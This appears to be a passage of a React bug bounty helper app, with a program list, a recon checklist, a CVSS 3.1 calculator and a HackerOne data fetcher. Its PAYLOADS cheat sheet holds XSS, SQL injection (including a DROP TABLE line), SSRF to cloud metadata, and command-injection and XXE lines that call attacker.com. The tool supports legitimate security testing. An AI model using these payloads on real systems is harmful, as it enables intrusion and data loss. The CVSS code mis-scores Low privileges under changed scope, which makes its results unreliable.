import React, { useState, useEffect, useCallback } from "react";

// ── Constants ─────────────────────────────────────────────────────────────────
const FALLBACK_PROGRAMS = [
  { id:1,  name:"Shopify",       handle:"shopify",        minBounty:500,  maxBounty:50000, scope:["*.shopify.com","*.myshopify.com","shopify-app-bridge"], tags:["web","api","app"],    responseTime:"3 days", reputation:97, live:false },
  { id:2,  name:"Coinbase",      handle:"coinbase",       minBounty:200,  maxBounty:50000, scope:["*.coinbase.com","api.coinbase.com","*.cbhh.me"],         tags:["web","api","crypto"], responseTime:"4 days", reputation:94, live:false },
  { id:3,  name:"GitHub",        handle:"github",         minBounty:617,  maxBounty:30000, scope:["github.com","api.github.com","*.github.com"],            tags:["web","api"],          responseTime:"2 days", reputation:96, live:false },
  { id:4,  name:"HackerOne",     handle:"security",       minBounty:500,  maxBounty:15000, scope:["*.hackerone.com","api.hackerone.com"],                   tags:["web","api"],          responseTime:"1 day",  reputation:99, live:false },
  { id:5,  name:"Uber",          handle:"uber",           minBounty:500,  maxBounty:10000, scope:["*.uber.com","api.uber.com","m.uber.com"],                tags:["web","api","mobile"], responseTime:"2 days", reputation:98, live:false },
  { id:6,  name:"Twitter / X",   handle:"x-bug-bounty",  minBounty:140,  maxBounty:15000, scope:["*.twitter.com","*.x.com","api.twitter.com"],             tags:["web","api","mobile"], responseTime:"5 days", reputation:85, live:false },
  { id:7,  name:"Airbnb",        handle:"airbnb",         minBounty:100,  maxBounty:10000, scope:["*.airbnb.com","api.airbnb.com"],                         tags:["web","api","mobile"], responseTime:"6 days", reputation:90, live:false },
  { id:8,  name:"Slack",         handle:"slack",          minBounty:100,  maxBounty:1750,  scope:["*.slack.com","api.slack.com","slack.com"],               tags:["web","api","app"],    responseTime:"3 days", reputation:93, live:false },
  { id:9,  name:"Dropbox",       handle:"dropbox",        minBounty:216,  maxBounty:32768, scope:["*.dropbox.com","api.dropbox.com","*.dropboxapi.com"],    tags:["web","api","mobile"], responseTime:"4 days", reputation:92, live:false },
  { id:10, name:"PayPal",        handle:"paypal",         minBounty:150,  maxBounty:10000, scope:["*.paypal.com","api.paypal.com","*.paypalobjects.com"],   tags:["web","api"],          responseTime:"7 days", reputation:88, live:false },
  { id:11, name:"Yelp",          handle:"yelp",           minBounty:100,  maxBounty:15000, scope:["*.yelp.com","api.yelp.com"],                             tags:["web","api"],          responseTime:"5 days", reputation:87, live:false },
  { id:12, name:"Snapchat",      handle:"snapchat",       minBounty:250,  maxBounty:30000, scope:["*.snapchat.com","*.snap.com","gcp.api.snapchat.com"],    tags:["web","api","mobile"], responseTime:"6 days", reputation:86, live:false },
  { id:13, name:"Yahoo",         handle:"yahoo",          minBounty:150,  maxBounty:15000, scope:["*.yahoo.com","*.yahooapis.com","*.aol.com"],             tags:["web","api"],          responseTime:"5 days", reputation:84, live:false },
  { id:14, name:"Mozilla",       handle:"mozilla",        minBounty:500,  maxBounty:10000, scope:["*.mozilla.org","*.firefox.com","accounts.firefox.com"],  tags:["web","api","app"],    responseTime:"3 days", reputation:95, live:false },
  { id:15, name:"Automattic",    handle:"automattic",     minBounty:150,  maxBounty:5000,  scope:["*.wordpress.com","*.wpvip.com","jetpack.com"],           tags:["web","api","app"],    responseTime:"4 days", reputation:91, live:false },
  { id:16, name:"GitLab",        handle:"gitlab",         minBounty:300,  maxBounty:20000, scope:["gitlab.com","*.gitlab.com","gitlab-runner"],             tags:["web","api","app"],    responseTime:"2 days", reputation:96, live:false },
  { id:17, name:"Brave",         handle:"brave",          minBounty:200,  maxBounty:5000,  scope:["*.brave.com","brave-browser","*.bravesoftware.com"],     tags:["web","app"],          responseTime:"5 days", reputation:89, live:false },
  { id:18, name:"Semrush",       handle:"semrush",        minBounty:200,  maxBounty:20000, scope:["*.semrush.com","api.semrush.com"],                       tags:["web","api"],          responseTime:"4 days", reputation:88, live:false },
  { id:19, name:"Kraken",        handle:"kraken",         minBounty:100,  maxBounty:10000, scope:["*.kraken.com","api.kraken.com"],                         tags:["web","api","crypto"], responseTime:"5 days", reputation:87, live:false },
  { id:20, name:"Grammarly",     handle:"grammarly",      minBounty:500,  maxBounty:5000,  scope:["*.grammarly.com","api.grammarly.com"],                   tags:["web","api","app"],    responseTime:"4 days", reputation:90, live:false },
];

const VULN_TYPES = [
  { id:"xss", label:"XSS", icon:"⚡", color:"#f59e0b", severity:"Medium" },
  { id:"sqli", label:"SQLi", icon:"🗃️", color:"#ef4444", severity:"Critical" },
  { id:"ssrf", label:"SSRF", icon:"🔄", color:"#8b5cf6", severity:"High" },
  { id:"idor", label:"IDOR", icon:"🔓", color:"#f97316", severity:"High" },
  { id:"rce", label:"RCE", icon:"💀", color:"#dc2626", severity:"Critical" },
  { id:"auth", label:"Auth Bypass", icon:"🛡️", color:"#ec4899", severity:"Critical" },
  { id:"info", label:"Info Disc", icon:"📄", color:"#06b6d4", severity:"Low" },
  { id:"csrf", label:"CSRF", icon:"🎭", color:"#10b981", severity:"Medium" },
  { id:"upload", label:"File Upload", icon:"📁", color:"#6366f1", severity:"High" },
  { id:"xxe", label:"XXE", icon:"📦", color:"#84cc16", severity:"High" },
];

const PAYLOADS = {
  xss:[`<script>alert(document.domain)</script>`,`"><img src=x onerror=alert(1)>`,`javascript:alert(document.cookie)`,`<svg onload=alert(1)>`,`'-alert(1)-'`,`\${alert(1)}`,`<iframe srcdoc="<script>alert(1)</script>">`,`"><details open ontoggle=alert(1)>`],
  sqli:[`' OR '1'='1`,`' UNION SELECT NULL,NULL,NULL--`,`1; DROP TABLE users--`,`' AND SLEEP(5)--`,`1' ORDER BY 1--`,`' OR 1=1#`,`admin'--`,`1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)`],
  ssrf:[`http://169.254.169.254/latest/meta-data/`,`http://localhost:22`,`http://[::]:80/`,`http://0177.0.0.1/`,`dict://localhost:11211/stat`,`file:///etc/passwd`,`http://metadata.google.internal/`,`gopher://localhost:25/_MAIL`],
  idor:[`?id=1 → ?id=2`,`/user/me → /user/1337`,`GUID substitution`,`Encoded IDs: decode + increment`,`HTTP param pollution`,`Array wrapping: id=1 → id[]=1&id[]=2`,`JSON key manipulation`,`Hash prediction attacks`],
  rce:[`; ls -la`,`| cat /etc/passwd`,"` whoami `",`$(id)`,`; curl attacker.com/$(whoami)`,`%0a ping -c 1 attacker.com`,`& nslookup attacker.com &`,`{env}`],
  auth:[`JWT alg:none attack`,`Empty password bypass`,`SQL truncation attack`,`Mass assignment on role`,`Password reset token prediction`,`OAuth state fixation`,`SAML signature wrapping`,`Cookie manipulation`],
  info:[`/.git/config`,`/.env`,`/robots.txt`,`/sitemap.xml`,`/.DS_Store`,`/phpinfo.php`,`/api/swagger.json`,`X-Debug headers`],
  csrf:[`Missing SameSite cookie flag`,`Referer header bypass`,`Token in URL param`,`JSON CSRF with fetch`,`Flash CSRF`,`Cross-origin form submission`,`Subdomain CSRF`,`CORS misconfiguration`],
  upload:[`PHP shell: shell.php.jpg`,`SVG with embedded JS`,`XXE via SVG upload`,`path traversal: ../../../shell.php`,`Double extension bypass`,`Null byte injection: file.php%00.jpg`,`MIME type mismatch`,`Magic bytes bypass`],
  xxe:[`<!ENTITY xxe SYSTEM "file:///etc/passwd">`,`<!ENTITY xxe SYSTEM "http://attacker.com/">`,`Blind XXE with out-of-band`,`XXE via SVG upload`,`XXE via XLSX file`,`Parameter entities`,`UTF-16 encoding bypass`,`SOAP XXE injection`],
};

const RECON_CHECKLIST = [
  { step:"Subdomain enumeration", tools:"subfinder, amass, assetfinder" },
  { step:"Port scanning", tools:"nmap, masscan" },
  { step:"Directory fuzzing", tools:"ffuf, gobuster, feroxbuster" },
  { step:"JS file analysis", tools:"LinkFinder, JSParser, xnLinkFinder" },
  { step:"API endpoint discovery", tools:"Kiterunner, Arjun" },
  { step:"Technology fingerprinting", tools:"whatweb, wappalyzer" },
  { step:"GitHub recon", tools:"truffleHog, gitleaks" },
  { step:"Shodan/Censys", tools:"shodan.io, search.censys.io" },
  { step:"WAF detection", tools:"wafw00f, identywaf" },
  { step:"SSL/TLS analysis", tools:"testssl.sh, sslscan" },
];

// CVSS 3.1 metric definitions
const CVSS_METRICS = {
  AV: {
    label: "Attack Vector", abbr: "AV", group: "Exploitability",
    desc: "How the vulnerability is exploited",
    options: [
      { value:"N", label:"Network", abbr:"N", score:0.85, desc:"Exploitable remotely over the network" },
      { value:"A", label:"Adjacent", abbr:"A", score:0.62, desc:"Requires access to the local network" },
      { value:"L", label:"Local", abbr:"L", score:0.55, desc:"Requires local access to the system" },
      { value:"P", label:"Physical", abbr:"P", score:0.2, desc:"Requires physical access to the device" },
    ]
  },
  AC: {
    label:"Attack Complexity", abbr:"AC", group:"Exploitability",
    desc:"Conditions beyond attacker control",
    options:[
      { value:"L", label:"Low", abbr:"L", score:0.77, desc:"No special conditions required" },
      { value:"H", label:"High", abbr:"H", score:0.44, desc:"Specific conditions must exist" },
    ]
  },
  PR: {
    label:"Privileges Required", abbr:"PR", group:"Exploitability",
    desc:"Level of privileges needed to exploit",
    options:[
      { value:"N", label:"None", abbr:"N", score:0.85, desc:"No privileges required" },
      { value:"L", label:"Low", abbr:"L", score:0.62, desc:"Basic user privileges required" },
      { value:"H", label:"High", abbr:"H", score:0.27, desc:"Admin-level privileges required" },
    ]
  },
  UI: {
    label:"User Interaction", abbr:"UI", group:"Exploitability",
    desc:"Whether a user must take action",
    options:[
      { value:"N", label:"None", abbr:"N", score:0.85, desc:"No user interaction needed" },
      { value:"R", label:"Required", abbr:"R", score:0.62, desc:"A user must perform an action" },
    ]
  },
  S: {
    label:"Scope", abbr:"S", group:"Scope",
    desc:"Can the vulnerability affect other components",
    options:[
      { value:"U", label:"Unchanged", abbr:"U", score:0, desc:"Exploited component only" },
      { value:"C", label:"Changed", abbr:"C", score:1, desc:"Can affect other components" },
    ]
  },
  C: {
    label:"Confidentiality", abbr:"C", group:"Impact",
    desc:"Impact on information disclosure",
    options:[
      { value:"N", label:"None", abbr:"N", score:0, desc:"No confidentiality impact" },
      { value:"L", label:"Low", abbr:"L", score:0.22, desc:"Some data loss or access" },
      { value:"H", label:"High", abbr:"H", score:0.56, desc:"Total loss of confidentiality" },
    ]
  },
  I: {
    label:"Integrity", abbr:"I", group:"Impact",
    desc:"Impact on data modification",
    options:[
      { value:"N", label:"None", abbr:"N", score:0, desc:"No integrity impact" },
      { value:"L", label:"Low", abbr:"L", score:0.22, desc:"Some modification possible" },
      { value:"H", label:"High", abbr:"H", score:0.56, desc:"Total loss of integrity" },
    ]
  },
  A: {
    label:"Availability", abbr:"A", group:"Impact",
    desc:"Impact on resource availability",
    options:[
      { value:"N", label:"None", abbr:"N", score:0, desc:"No availability impact" },
      { value:"L", label:"Low", abbr:"L", score:0.22, desc:"Reduced performance or availability" },
      { value:"H", label:"High", abbr:"H", score:0.56, desc:"Total loss of availability" },
    ]
  },
};

const CVSS_DEFAULTS = { AV:"N", AC:"L", PR:"N", UI:"N", S:"U", C:"L", I:"L", A:"L" };

// CVSS 3.1 scoring formula
function calcCVSS(sel) {
  const m = CVSS_METRICS;
  const v = (key) => m[key].options.find(o => o.value === sel[key])?.score ?? 0;

  const ISCBase = 1 - (1 - v("C")) * (1 - v("I")) * (1 - v("A"));
  const scopeChanged = sel.S === "C";

  const ISC = scopeChanged
    ? 7.52 * (ISCBase - 0.029) - 3.25 * Math.pow(ISCBase - 0.02, 15)
    : 6.42 * ISCBase;

  // PR score adjustment for Changed scope
  let prScore = v("PR");
  if (scopeChanged) {
    if (sel.PR === "L") prScore = 0.50;
    if (sel.PR === "H") prScore = 0.50;
  }

  const ESC = 8.22 * v("AV") * v("AC") * prScore * v("UI");

  let raw = 0;
  if (ISC <= 0) { raw = 0; }
  else if (!scopeChanged) { raw = Math.min(ISC + ESC, 10); }
  else { raw = Math.min(1.08 * (ISC + ESC), 10); }

  // Round up to 1 decimal
  const score = raw === 0 ? 0 : Math.ceil(raw * 10) / 10;
  return score;
}

function cvssRating(score) {
  if (score === 0) return { label:"None", color:"#6b7280" };
  if (score < 4) return { label:"Low", color:"#06b6d4" };
  if (score < 7) return { label:"Medium", color:"#f59e0b" };
  if (score < 9) return { label:"High", color:"#f97316" };
  return { label:"Critical", color:"#dc2626" };
}

function cvssVector(sel) {
  return `CVSS:3.1/AV:${sel.AV}/AC:${sel.AC}/PR:${sel.PR}/UI:${sel.UI}/S:${sel.S}/C:${sel.C}/I:${sel.I}/A:${sel.A}`;
}

const NOTES_KEY = "0xhunt_notes";
const FINDINGS_KEY = "0xhunt_findings";
const getSeverityColor = s => ({Critical:"#dc2626",High:"#f97316",Medium:"#f59e0b",Low:"#06b6d4",Info:"#6b7280"}[s]||"#6b7280");
const fmt = n => n ? `$${Number(n).toLocaleString()}` : "—";

// ── CVSS Calculator Tab ────────────────────────────────────────────────────────
function CVSSTab({ showToast, findings, setFindings, currentProgram }) {
  const [sel, setSel] = useState({ ...CVSS_DEFAULTS });
  const [history, setHistory] = useState([]);
  const [patchTitle, setPatchTitle] = useState("");
  const [showSave, setShowSave] = useState(false);

  const score = calcCVSS(sel);
  const { label, color } = cvssRating(score);
  const vector = cvssVector(sel);

  const copyVector = () => { navigator.clipboard.writeText(vector); showToast("Vector copied!"); };

  const saveToFindings = () => {
    if (!patchTitle.trim()) return;
    setFindings(f => [{
      title: patchTitle,
      severity: label,
      url: "",
      notes: `CVSS 3.1 Score: ${score} (${label})\nVector: ${vector}`,
      id: Date.now(),
      date: new Date().toLocaleDateString(),
      program: currentProgram?.name || "—",
      cvss: score,
    }, ...f]);
    setHistory(h => [{ sel: {...sel}, score, label, vector, title: patchTitle, ts: new Date().toLocaleTimeString() }, ...h.slice(0, 9)]);
    setPatchTitle("");
    setShowSave(false);
    showToast("Saved to Findings! 🎯");
  };

  const reset = () => { setSel({...CVSS_DEFAULTS}); };

  const groups = [
    { name: "Exploitability", keys: ["AV","AC","PR","UI"], color: "#f97316" },
    { name: "Scope", keys: ["S"], color: "#8b5cf6" },
    { name: "Impact", keys: ["C","I","A"], color: "#dc2626" },
  ];

  // Gauge arc path
  const gaugeAngle = (score / 10) * 180;
  const toRad = deg => (deg * Math.PI) / 180;
  const cx = 110, cy = 100, r = 80;
  const arcX = cx + r * Math.cos(toRad(180 - gaugeAngle));
  const arcY = cy - r * Math.sin(toRad(180 - gaugeAngle));

  return (
    <div>
      <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:14 }}>
        <div>
          <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc" }}>CVSS 3.1 Calculator</div>
          <div style={{ fontSize:10, color:"#4b5563", marginTop:2 }}>Common Vulnerability Scoring System</div>
        </div>
        <button onClick={reset} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"5px 10px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>↺ Reset</button>
      </div>

      {/* Score display — gauge */}
      <div style={{ background:"#161b22", border:`1px solid ${color}40`, borderRadius:12, padding:"20px 16px 16px", marginBottom:16, textAlign:"center" }}>
        <svg width="220" height="120" viewBox="0 0 220 120" style={{ overflow:"visible" }}>
          {/* Track */}
          <path d={`M ${cx-r} ${cy} A ${r} ${r} 0 0 1 ${cx+r} ${cy}`} fill="none" stroke="#1f2937" strokeWidth="12" strokeLinecap="round" />
          {/* Colored arc */}
          {score > 0 && (
            <path d={`M ${cx-r} ${cy} A ${r} ${r} 0 ${gaugeAngle > 90 ? 1 : 0} 1 ${arcX} ${arcY}`} fill="none" stroke={color} strokeWidth="12" strokeLinecap="round" style={{ filter:`drop-shadow(0 0 6px ${color}80)` }} />
          )}
          {/* Tick marks */}
          {[0,1,2,3,4,5,6,7,8,9,10].map(v => {
            const a = toRad(180 - (v/10)*180);
            const x1 = cx + (r-6) * Math.cos(a); const y1 = cy - (r-6) * Math.sin(a);
            const x2 = cx + (r+6) * Math.cos(a); const y2 = cy - (r+6) * Math.sin(a);
            return <line key={v} x1={x1} y1={y1} x2={x2} y2={y2} stroke={v<=score?"#374151":"#1f2937"} strokeWidth={v%5===0?2:1} />;
          })}
          {/* Labels */}
          {[0,2,4,6,8,10].map(v => {
            const a = toRad(180 - (v/10)*180);
            const lx = cx + (r+18) * Math.cos(a); const ly = cy - (r+18) * Math.sin(a);
            return <text key={v} x={lx} y={ly} fill="#4b5563" fontSize="9" textAnchor="middle" dominantBaseline="middle">{v}</text>;
          })}
          {/* Score */}
          <text x={cx} y={cy-10} fill={color} fontSize="36" fontWeight="700" textAnchor="middle" dominantBaseline="middle" style={{ fontFamily:"monospace" }}>{score.toFixed(1)}</text>
          <text x={cx} y={cy+18} fill={color} fontSize="13" fontWeight="700" textAnchor="middle">{label}</text>
        </svg>

        {/* Vector string */}
        <div style={{ background:"#0d1117", borderRadius:6, padding:"8px 10px", marginTop:4, display:"flex", alignItems:"center", gap:8 }}>
          <div style={{ fontSize:9, color:"#4b5563", wordBreak:"break-all", flex:1, textAlign:"left", letterSpacing:0.3 }}>{vector}</div>
          <button onClick={copyVector} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:4, padding:"4px 8px", fontSize:9, cursor:"pointer", fontFamily:"inherit", flexShrink:0 }}>📋</button>
        </div>
      </div>

      {/* Metric groups */}
      {groups.map(group => (
        <div key={group.name} style={{ marginBottom:14 }}>
          <div style={{ fontSize:10, color:group.color, letterSpacing:2, marginBottom:8, display:"flex", alignItems:"center", gap:6 }}>
            <span style={{ width:3, height:12, background:group.color, display:"inline-block", borderRadius:2 }} />
            {group.name.toUpperCase()}
          </div>
          {group.keys.map(key => {
            const metric = CVSS_METRICS[key];
            return (
              <div key={key} style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:"12px 14px", marginBottom:8 }}>
                <div style={{ display:"flex", justifyContent:"space-between", marginBottom:6 }}>
                  <div>
                    <span style={{ fontSize:12, fontWeight:700, color:"#f8fafc" }}>{metric.label}</span>
                    <span style={{ fontSize:10, color:"#4b5563", marginLeft:6 }}>({key})</span>
                  </div>
                  <span style={{ fontSize:10, color:"#6b7280", background:"#0d1117", padding:"2px 6px", borderRadius:4 }}>
                    {metric.options.find(o=>o.value===sel[key])?.label}
                  </span>
                </div>
                <div style={{ fontSize:10, color:"#4b5563", marginBottom:8 }}>{metric.desc}</div>
                <div style={{ display:"flex", gap:6, flexWrap:"wrap" }}>
                  {metric.options.map(opt => {
                    const active = sel[key] === opt.value;
                    return (
                      <button key={opt.value} onClick={() => setSel(s=>({...s,[key]:opt.value}))}
                        title={opt.desc}
                        style={{
                          background: active ? group.color+"25" : "#0d1117",
                          border: `1px solid ${active ? group.color : "#374151"}`,
                          color: active ? group.color : "#6b7280",
                          borderRadius:6, padding:"6px 12px", fontSize:11,
                          cursor:"pointer", fontFamily:"inherit", fontWeight: active ? 700 : 400,
                          transition:"all 0.15s",
                          boxShadow: active ? `0 0 8px ${group.color}30` : "none",
                        }}>
                        {opt.label}
                      </button>
                    );
                  })}
                </div>
                {/* Show description of selected */}
                <div style={{ fontSize:10, color:"#6b7280", marginTop:6, fontStyle:"italic" }}>
                  → {metric.options.find(o=>o.value===sel[key])?.desc}
                </div>
              </div>
            );
          })}
        </div>
      ))}

      {/* Score breakdown */}
      <div style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:14, marginBottom:14 }}>
        <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:10 }}>// SCORE BREAKDOWN</div>
        <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr", gap:8 }}>
          {[
            ["Attack Vector", CVSS_METRICS.AV.options.find(o=>o.value===sel.AV)?.label, "#f97316"],
            ["Attack Complexity", CVSS_METRICS.AC.options.find(o=>o.value===sel.AC)?.label, "#f97316"],
            ["Privileges Required", CVSS_METRICS.PR.options.find(o=>o.value===sel.PR)?.label, "#f97316"],
            ["User Interaction", CVSS_METRICS.UI.options.find(o=>o.value===sel.UI)?.label, "#f97316"],
            ["Scope", CVSS_METRICS.S.options.find(o=>o.value===sel.S)?.label, "#8b5cf6"],
            ["Confidentiality", CVSS_METRICS.C.options.find(o=>o.value===sel.C)?.label, "#dc2626"],
            ["Integrity", CVSS_METRICS.I.options.find(o=>o.value===sel.I)?.label, "#dc2626"],
            ["Availability", CVSS_METRICS.A.options.find(o=>o.value===sel.A)?.label, "#dc2626"],
          ].map(([label, val, c]) => (
            <div key={label} style={{ background:"#0d1117", borderRadius:6, padding:"8px 10px" }}>
              <div style={{ fontSize:9, color:"#4b5563" }}>{label}</div>
              <div style={{ fontSize:12, fontWeight:700, color:c, marginTop:2 }}>{val}</div>
            </div>
          ))}
        </div>
      </div>

      {/* HackerOne bounty estimate */}
      <div style={{ background: score >= 9 ? "#1a0a0a" : score >= 7 ? "#1a0f00" : score >= 4 ? "#141008" : "#0a1010", border:`1px solid ${color}30`, borderRadius:10, padding:14, marginBottom:14 }}>
        <div style={{ fontSize:10, color:color, letterSpacing:1, marginBottom:8 }}>// H1 BOUNTY ESTIMATE</div>
        <div style={{ fontSize:13, color:"#e2e8f0", fontWeight:600 }}>
          {score >= 9 ? "🔴 $5,000 – $50,000+ — Critical severity" :
           score >= 7 ? "🟠 $1,000 – $15,000 — High severity" :
           score >= 4 ? "🟡 $300 – $2,500 — Medium severity" :
           score > 0  ? "🔵 $50 – $500 — Low severity" :
           "⚪ No bounty — Informational"}
        </div>
        <div style={{ fontSize:10, color:"#4b5563", marginTop:4 }}>Estimate varies by program. Scope & impact matter most.</div>
      </div>

      {/* Save to findings */}
      {!showSave ? (
        <button onClick={() => setShowSave(true)} style={{ width:"100%", background:`linear-gradient(135deg,${color},${color}cc)`, color:"#fff", border:"none", borderRadius:8, padding:"12px", fontSize:13, fontWeight:700, cursor:"pointer", fontFamily:"inherit", marginBottom:14 }}>
          🎯 Save to Findings ({score.toFixed(1)} · {label})
        </button>
      ) : (
        <div style={{ background:"#161b22", border:`1px solid ${color}40`, borderRadius:10, padding:14, marginBottom:14 }}>
          <div style={{ fontSize:11, color:color, marginBottom:8, letterSpacing:1 }}>SAVE AS FINDING</div>
          <input value={patchTitle} onChange={e => setPatchTitle(e.target.value)} placeholder="e.g. Stored XSS via profile bio field" style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", marginBottom:10 }} />
          <div style={{ display:"flex", gap:8 }}>
            <button onClick={saveToFindings} disabled={!patchTitle.trim()} style={{ flex:1, background:`linear-gradient(135deg,${color},${color}cc)`, color:"#fff", border:"none", borderRadius:6, padding:"10px", fontSize:12, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>✓ Save</button>
            <button onClick={() => setShowSave(false)} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"10px 14px", cursor:"pointer", fontFamily:"inherit" }}>✕</button>
          </div>
        </div>
      )}

      {/* History */}
      {history.length > 0 && (
        <div>
          <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:8 }}>// RECENT CALCULATIONS</div>
          {history.map((h, i) => (
            <div key={i} onClick={() => setSel({...h.sel})} style={{ background:"#161b22", border:`1px solid ${cvssRating(h.score).color}30`, borderLeft:`3px solid ${cvssRating(h.score).color}`, borderRadius:8, padding:"10px 12px", marginBottom:6, cursor:"pointer", display:"flex", justifyContent:"space-between", alignItems:"center" }}>
              <div>
                <div style={{ fontSize:12, color:"#e2e8f0", fontWeight:600 }}>{h.title}</div>
                <div style={{ fontSize:10, color:"#4b5563", marginTop:2 }}>{h.ts}</div>
              </div>
              <div style={{ textAlign:"right" }}>
                <div style={{ fontSize:16, fontWeight:700, color:cvssRating(h.score).color }}>{h.score.toFixed(1)}</div>
                <div style={{ fontSize:9, color:cvssRating(h.score).color }}>{h.label}</div>
              </div>
            </div>
          ))}
        </div>
      )}
    </div>
  );
}

// ── Live Programs Tab ──────────────────────────────────────────────────────────
function ProgramsTab({ showToast, onSelectProgram, setTab, setRecon }) {
  const [programs, setPrograms] = useState([]);
  const [loading, setLoading] = useState(false);
  const [isLive, setIsLive] = useState(false);
  const [error, setError] = useState(null);
  const [search, setSearch] = useState("");
  const [sortBy, setSortBy] = useState("bounty");
  const [filterTag, setFilterTag] = useState("all");
  const [selected, setSelected] = useState(null);
  const [page, setPage] = useState(1);
  const PER_PAGE = 12;

  const fetchLive = useCallback(async () => {
    setLoading(true); setError(null);

    // Strategy 1: Try allorigins CORS proxy → HackerOne REST API
    // Strategy 2: Try corsproxy.io
    // Strategy 3: Try api.allorigins with callback
    const H1_URL = "https://api.hackerone.com/v1/hackers/programs?page[size]=100&page[number]=1";
    const PROXIES = [
      `https://api.allorigins.win/get?url=${encodeURIComponent(H1_URL)}`,
      `https://corsproxy.io/?${encodeURIComponent(H1_URL)}`,
      `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(H1_URL)}`,
    ];

    const parseH1Data = (raw) => {
      const data = typeof raw === "string" ? JSON.parse(raw) : raw;
      // allorigins wraps in { contents: "..." }
      const body = data.contents ? JSON.parse(data.contents) : data;
      return (body.data || []).map((p, i) => {
        const a = p.attributes || {};
        return {
          id: i, name: a.name || p.id, handle: a.handle || p.id,
          minBounty: a.min_bounty_table_value || 0,
          maxBounty: a.max_bounty_table_value || 0,
          scope: (a.targets?.in_scope || []).slice(0, 6).map(s => s.asset_identifier || "").filter(Boolean),
          tags: [a.offers_bounties ? "bounty" : "vdp", ...(a.targets?.in_scope || []).slice(0, 2).map(s => (s.asset_type || "").toLowerCase()).filter(Boolean)].filter((v, i, arr) => arr.indexOf(v) === i).slice(0, 4),
          responseTime: a.average_time_to_first_program_response_in_business_hours ? `${Math.round(a.average_time_to_first_program_response_in_business_hours / 8)}d avg` : "—",
          reputation: a.signal != null ? Math.min(100, Math.round(70 + a.signal * 10)) : 80,
          offersBounties: a.offers_bounties, submissionState: a.submission_state, live: true,
        };
      }).filter(p => p.submissionState === "open");
    };

    for (const proxyUrl of PROXIES) {
      try {
        const res = await fetch(proxyUrl, { headers: { Accept: "application/json" } });
        if (!res.ok) continue;
        const raw = await res.json();
        const mapped = parseH1Data(raw);
        if (mapped.length === 0) continue;
        setPrograms(mapped); setIsLive(true);
        showToast(`🔴 ${mapped.length} live programs`);
        setLoading(false); return;
      } catch { continue; }
    }

    // All proxies failed — use expanded curated fallback
    setPrograms(FALLBACK_PROGRAMS); setIsLive(false);
    setError("Live data unavailable — showing curated programs. Tap ↻ to retry.");
    setLoading(false);
  }, []);

  useEffect(()=>{ fetchLive(); },[]);

  const TAGS = ["all","bounty","vdp","web","api","mobile","app"];
  const filtered = programs.filter(p=>{
    const q=search.toLowerCase();
    return (!q||p.name.toLowerCase().includes(q)||p.handle.toLowerCase().includes(q)||p.tags.some(t=>t.includes(q)))&&(filterTag==="all"||p.tags.includes(filterTag));
  }).sort((a,b)=>sortBy==="bounty"?(b.maxBounty-a.maxBounty):sortBy==="reputation"?(b.reputation-a.reputation):a.name.localeCompare(b.name));
  const paginated = filtered.slice(0, page*PER_PAGE);

  if (selected) return <ProgramDetail p={selected} onBack={()=>setSelected(null)} showToast={showToast}
    onRecon={()=>{ onSelectProgram(selected); setTab("recon"); setRecon(RECON_CHECKLIST.map(r=>({...r,done:false}))); }}
    onAI={()=>{ onSelectProgram(selected); setTab("ai"); }} />;

  return (
    <div>
      <div style={{ display:"flex", alignItems:"center", justifyContent:"space-between", marginBottom:10, padding:"7px 11px", background:isLive?"#0a1a0f":"#141008", border:`1px solid ${isLive?"#00ff6430":"#f59e0b30"}`, borderRadius:8 }}>
        <div style={{ display:"flex", alignItems:"center", gap:7 }}>
          <span style={{ width:7, height:7, borderRadius:"50%", background:loading?"#6b7280":isLive?"#00ff64":"#f59e0b", display:"inline-block", boxShadow:loading?"none":`0 0 6px ${isLive?"#00ff64":"#f59e0b"}` }} />
          <span style={{ fontSize:10, color:loading?"#6b7280":isLive?"#00ff64":"#f59e0b" }}>
            {loading?"Trying live sources...":isLive?`LIVE · ${programs.length} programs`:`CURATED · ${programs.length} programs`}
          </span>
        </div>
        <button onClick={fetchLive} disabled={loading} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:5, padding:"3px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{loading?"…":"↻"}</button>
      </div>
      {error && <div style={{ fontSize:10, color:"#6b7280", marginBottom:8, padding:"5px 10px", background:"#161b22", borderRadius:6 }}>⚠️ {error}</div>}
      <input value={search} onChange={e=>{setSearch(e.target.value);setPage(1);}} placeholder="🔍  Search name, handle, tag..." style={{ width:"100%", background:"#161b22", border:"1px solid #00ff6430", borderRadius:8, padding:"9px 13px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", marginBottom:9 }} />
      <div style={{ display:"flex", gap:5, marginBottom:9, overflowX:"auto", paddingBottom:2 }}>
        {TAGS.map(t=><button key={t} onClick={()=>{setFilterTag(t);setPage(1);}} style={{ background:filterTag===t?"#00ff6420":"#161b22", border:`1px solid ${filterTag===t?"#00ff64":"#374151"}`, color:filterTag===t?"#00ff64":"#6b7280", borderRadius:5, padding:"3px 9px", fontSize:10, cursor:"pointer", fontFamily:"inherit", whiteSpace:"nowrap", flexShrink:0 }}>{t}</button>)}
      </div>
      <div style={{ display:"flex", gap:5, marginBottom:12, alignItems:"center" }}>
        <span style={{ fontSize:10, color:"#4b5563" }}>SORT:</span>
        {["bounty","reputation","name"].map(s=><button key={s} onClick={()=>setSortBy(s)} style={{ background:sortBy===s?"#374151":"none", border:"1px solid #374151", color:sortBy===s?"#e2e8f0":"#4b5563", borderRadius:4, padding:"3px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{s}</button>)}
